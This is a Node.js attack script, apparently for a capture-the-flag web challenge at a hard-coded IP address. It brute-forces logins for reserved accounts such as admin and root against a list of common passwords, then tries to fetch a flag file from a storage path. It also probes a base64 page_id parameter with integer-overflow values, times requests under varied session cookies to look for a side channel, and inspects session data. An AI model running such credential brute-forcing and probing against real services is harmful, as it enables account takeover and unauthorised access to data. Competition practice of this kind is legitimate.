// probe66: 预置名口令矩阵 + page_id 溢出边界 + /cos 时序受控 + 会话角色探针
const HOST = '110.42.47.164';
const PORT = process.argv[2] || '32073';
const B = `http://${HOST}:${PORT}`;

const j = async (path, opt = {}) => {
  const r = await fetch(B + path, opt);
  const t = await r.text();
  return { status: r.status, text: t, sc: r.headers.getSetCookie?.() || [] };
};
const reg = async (u, p) => {
  const r = await j('/api/register', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ username: u, password: p }) });
  const m = r.sc.join(';').match(/sid=([0-9a-f]+)/);
  return { status: r.status, sid: m ? m[1] : null, text: r.text };
};
const login = async (u, p) => {
  const r = await j('/api/login', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ username: u, password: p }) });
  const m = r.sc.join(';').match(/sid=([0-9a-f]+)/);
  return { status: r.status, sid: m ? m[1] : null, text: r.text };
};

const RESERVED = ['admin', 'administrator', 'root', 'coinsheep', 'isctf', 'owner', 'webmaster', 'master',
  'sys', 'web', 'www', 'tmp', 'dev', 'ftp', 'dns', 'Admin', 'ADMIN', 'site', 'blog', 'note'];

const PW = (n) => [
  '', ' ', '  ', n, n + n, n.toUpperCase(), n[0].toUpperCase() + n.slice(1),
  n + '123', n + '1234', n + '12345', n + '123456', n + '2026', n + '2025', n + '2024',
  n + '_2026', n + '-2026', n + '@2026', '2026', '2025', '123456', '12345678', 'password',
  'admin', 'root', 'toor', 'test', 'guest', 'changeme', 'secret', 'flag', 'isctf2026',
  'ISCTF2026', 'Blog2026', 'blog2026', 'suisuinian', '碎碎念', 'coinsheep2026',
  'Coinsheep@2026', 'Passw0rd!', 'P@ssw0rd', 'qwer1234', 'abc123',
];

(async () => {
  console.log(`target ${B}`);

  console.log('\n=== 1) 预置名 × 口令矩阵');
  const found = [];
  for (const u of RESERVED) {
    for (const p of PW(u)) {
      const r = await login(u, p);
      if (r.status === 200) {
        const me = await j('/api/me', { headers: { cookie: `sid=${r.sid}` } });
        const cos = await j('/cos/blog-assets-1250000000/flag-part2.txt', { headers: { cookie: `sid=${r.sid}` } });
        console.log(`\n%%%% HIT ${u} / ${JSON.stringify(p)} -> me=${me.text.trim()} cos=${cos.status}`);
        if (cos.status === 200) { console.log(`\n%%%% FLAG %%%%\n${cos.text}\n`); process.exit(0); }
        found.push(`${u}/${p} me=${me.text.trim()}`);
      }
    }
  }
  console.log(`  矩阵完成，命中 ${found.length}: ${found.join(' | ') || '无'}`);

  console.log('\n=== 2) page_id 整数溢出边界');
  const b64 = (s) => Buffer.from(s).toString('base64');
  const nums = ['2147483646', '2147483647', '2147483648', '2147483649', '4294967295', '4294967296',
    '9223372036854775807', '9223372036854775808', '18446744073709551615', '18446744073709551616',
    '99999999999999999999', '0', '-1', '-2026'];
  const g = await reg('p66g' + Math.random().toString(36).slice(2, 8), 'Passw0rd!');
  for (const n of nums) {
    const r = await j('/api/posts?page_id=' + encodeURIComponent(b64(n)), { headers: { cookie: `sid=${g.sid}` } });
    console.log(`  ${n.padEnd(22)} ${r.status} ${r.text.slice(0, 90).replace(/\n/g, ' ')}`);
  }

  console.log('\n=== 3) /cos 时序受控（交替 20 轮）');
  const seq = [
    ['无cookie', {}],
    ['guest', { cookie: `sid=${g.sid}` }],
    ['bogus', { cookie: 'sid=' + 'a'.repeat(32) }],
    ['empty', { cookie: 'sid=' }],
  ];
  const acc = { '无cookie': [], guest: [], bogus: [], empty: [] };
  for (let i = 0; i < 20; i++) {
    for (const [k, h] of seq) {
      const t0 = performance.now();
      await j('/cos/blog-assets-1250000000/flag-part2.txt', { headers: h });
      acc[k].push(performance.now() - t0);
    }
  }
  for (const k of Object.keys(acc)) {
    const a = acc[k].sort((x, y) => x - y);
    console.log(`  ${k.padEnd(8)} min=${a[0].toFixed(1)} med=${a[10].toFixed(1)} max=${a[a.length - 1].toFixed(1)}`);
  }

  console.log('\n=== 4) 会话对象是否带 role 以外的字段（/api/me 全量）');
  const me2 = await j('/api/me', { headers: { cookie: `sid=${g.sid}` } });
  console.log('  ' + me2.text.trim());

  console.log('\n=== 5) guest 会话 + register 后立刻 me（是否复用同名会话）');
  const u5 = 'p66r' + Math.random().toString(36).slice(2, 8);
  const r5 = await reg(u5, 'p');
  const me5 = await j('/api/me', { headers: { cookie: `sid=${r5.sid}` } });
  console.log(`  reg=${r5.status} me=${me5.text.trim()}`);
})();
